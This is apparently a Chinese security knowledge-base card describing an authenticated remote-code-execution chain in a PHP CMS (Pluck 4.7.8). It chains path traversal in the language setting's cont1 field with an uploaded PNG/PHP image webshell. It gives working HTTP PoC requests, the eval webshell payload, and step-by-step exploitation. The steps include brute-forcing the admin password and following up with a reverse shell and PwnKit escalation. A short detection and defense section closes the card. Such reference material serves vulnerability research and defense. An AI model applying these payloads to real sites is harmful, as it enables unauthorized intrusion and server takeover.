---
id: web-php-file-inclusion-language-pref-path-traversal-image-polyglot-rce
title: 某 CMS 后台语言设置 cont1 路径穿越写入 langpref.php：任意页面包含已上传图片马触发 PHP 执行（环境版本 4.7.8）
type: scenario
domain: web
path: web/php/file-inclusion
technique: language-pref-path-traversal-include-image-polyglot
tags:
- web
- php
- cms
- file-inclusion
- path-traversal
- file-write
- image-upload
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-14'
verification:
  verified_by: V1063
  verified_at: '2026-12-11T04:45:21+08:00'
  notes: 已对照原文PRIV-8节与图23-28核对：action=images上传PNG头+<?php的2.png（图24-25）、action=language cont1=../../../images/2.png写入data/settings/langpref.php（原文文字）、访问192.168.111.203/login.php渲染PHP7.4.33 phpinfo（图28）链成立；版本4.7.8与弱口令123456均原文明确，属测试环境版本未填affected_versions正确。dedup核对：top候选upload-jpg-script-tag-lfi(cos0.9024)依赖现成admin.php?file=包含参数，本卡为固定包含点+语言设置写可控路径+上传图片马组合，判new成立。已修正一处过度表述（PNG头原文未展示内容检测，非绕过实证）。
affected_versions: Pluck CMS <=4.7.10（原文明确标注，4.7.2 亦受影响）
url: /docs/web/php/file-inclusion/web-php-file-inclusion-language-pref-path-traversal-image-polyglot-rce/
draft: false
kb_aliases:
- 语言设置 getshell
- langpref.php 包含
- cont1 路径穿越
- action=language RCE
- 图片马 语言偏好 包含
- admin.php action=language
---

## 一句话结论

某 CMS 后台的 `admin.php?action=language` 语言设置把 `cont1` 参数原样写入 `data/settings/langpref.php`，且该文件被站点每个页面包含；攻击者先用 `admin.php?action=images` 上传 PNG 头 + PHP 代码的图片马，再把 `cont1` 设为 `../../../images/2.png`，任意页面加载 langpref 时就会包含该图片并把其中的 `<?php ?>` 当代码执行，形成后台 RCE（文章环境版本 4.7.8，前提是拿到后台账号，本文为弱口令 123456）。

## 原理

- **写入点**：后台语言设置接口接收 `cont1`（语言文件值）与 `save` 参数，把 `cont1` 原样保存进 `data/settings/langpref.php`；没有任何路径白名单/`../` 过滤，也没有把值当作纯文本转义。
- **包含点**：`langpref.php` 是站点语言控制文件，几乎所有页面（如 `/login.php`）都会包含它；当 `cont1` 是一个文件路径时，应用会去包含该路径指向的文件。
- **路径穿越到上传目录**：`cont1=../../../images/2.png` 从 `data/settings/` 出发向上穿越，指向 Web 根下 `images/2.png`——正好是后台图片管理 `admin.php?action=images` 上传的图片位置。
- **图片马**：上传文件以 PNG 头开头（`copy 0.png/b+1.php/a 2.png` 或直接在 PNG 内容后追加 PHP）以符合图片管理功能的上传预期（原文未展示内容检测，PNG 头是图片马惯例而非绕过实证），扩展名保持 `.png`；PHP 的 `include` 只按文件内容解析 PHP 标签，不看扩展名，因此图片中的 `<?php @eval($_REQUEST['a']);phpinfo();?>` 被执行。
- **为什么需要两条腿**：单独的图片上传只写文件不执行；单独的语言设置只写配置不执行；把“可写配置（可控路径）”与“可上传文件（可控内容）”在同一个 include 点拼起来，才形成从后台功能到 RCE 的完整链。
- 文章实测：上传后访问 `/login.php` 直接渲染 PHP 7.4.33 的 phpinfo，链打通。

## 触发条件

- 目标为使用 `admin.php?action=language` + `data/settings/langpref.php` 结构的 PHP CMS（文章环境 4.7.8）。
- 攻击者拥有后台账号（本文为弱口令 123456；有登录尝试次数限制可先爆破或社工）。
- 后台图片管理 `admin.php?action=images` 允许上传图片文件（PHP 标签不校验），且上传目录可被 Web 访问。
- `cont1` 写入 langpref.php 无路径校验，站点页面包含该文件。

## 利用步骤

1. 制作图片马：PNG 文件头 + `<?php @eval($_REQUEST['a']);phpinfo();?>`（`copy 0.png/b+1.php/a 2.png`）。
2. 登录后台，在“管理图片”处上传 `2.png`（`POST /admin.php?action=images`，字段 `imagefile`）。
3. 抓语言设置请求 `POST /admin.php?action=language`，把 `cont1` 改为 `../../../images/2.png`，`save=Save` 提交。
4. 访问主页/任意页面（如 `/login.php`），langpref.php 包含图片马，phpinfo 渲染/`?a=system(...)` 执行命令。
5. 后续可上传 msf elf 或反弹 shell 继续提权（文章用 msf + PwnKit）。

## PoC

```http
POST /admin.php?action=images HTTP/1.1
Host: target
Cookie: PHPSESSID=<后台会话>
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryXoIVbKr7nqqbQEqm

------WebKitFormBoundaryXoIVbKr7nqqbQEqm
Content-Disposition: form-data; name="imagefile"; filename="2.png"
Content-Type: image/png

<PNG 头二进制>
<?php @eval($_REQUEST['a']);phpinfo();?>
------WebKitFormBoundaryXoIVbKr7nqqbQEqm--
```

```http
POST /admin.php?action=language HTTP/1.1
Host: target
Cookie: PHPSESSID=<后台会话>
Content-Type: application/x-www-form-urlencoded

cont1=../../../images/2.png&save=Save
```

```text
# 保存进 data/settings/langpref.php 的值指向 /images/2.png
# 访问 http://target/login.php 渲染 PHP 7.4.33 phpinfo()，图片马中的 PHP 被执行
```

## 变体与关联

- 变体：`cont1` 也可指向其他可写/可上传位置（日志、session 文件、其他上传目录），按目录深度调整 `../` 层数。
- 变体：图片马换 `GIF89a` 头、`<script language="php">`、短标签等；上传接口若二次渲染则需保留载荷的图片马。
- 关联：[[web-php-file-inclusion-upload-jpg-script-tag-lfi]]（上传图片 + 文件包含执行 PHP，通用思路）；[[web-php-rce-cmseasy-language-admin-add-action-array-injection]]（语言包写入 PHP 文件的另一形态）；[[web-generic-file-upload-finecms-avatar-base64-php-webshell]]（头像上传直接写 PHP 的同类链）。
- 边界：需要后台账号；若站点关闭 include 或对 langpref 值做路径白名单/转义，链不成立。

## 检测与防御

- 检测：`action=language` 的 `cont1` 含 `../`、绝对路径或上传目录；`data/settings/langpref.php` 内容出现外部文件路径；上传目录出现 .png 内嵌 `<?php`、`$_REQUEST`、`eval`；访问页面时 include 非语言文件。
- 防御：语言设置的值做白名单（只允许已知语言标识），写入前拒绝路径分隔符与 `..`；langpref 只做常量/数组定义并用固定文件名 include；上传图片做魔数与二次渲染、禁止 PHP 标签；后台强制强口令与登录限速；Web 目录禁止 .png 被 include（无法从配置保证时应在应用层杜绝可控 include）。
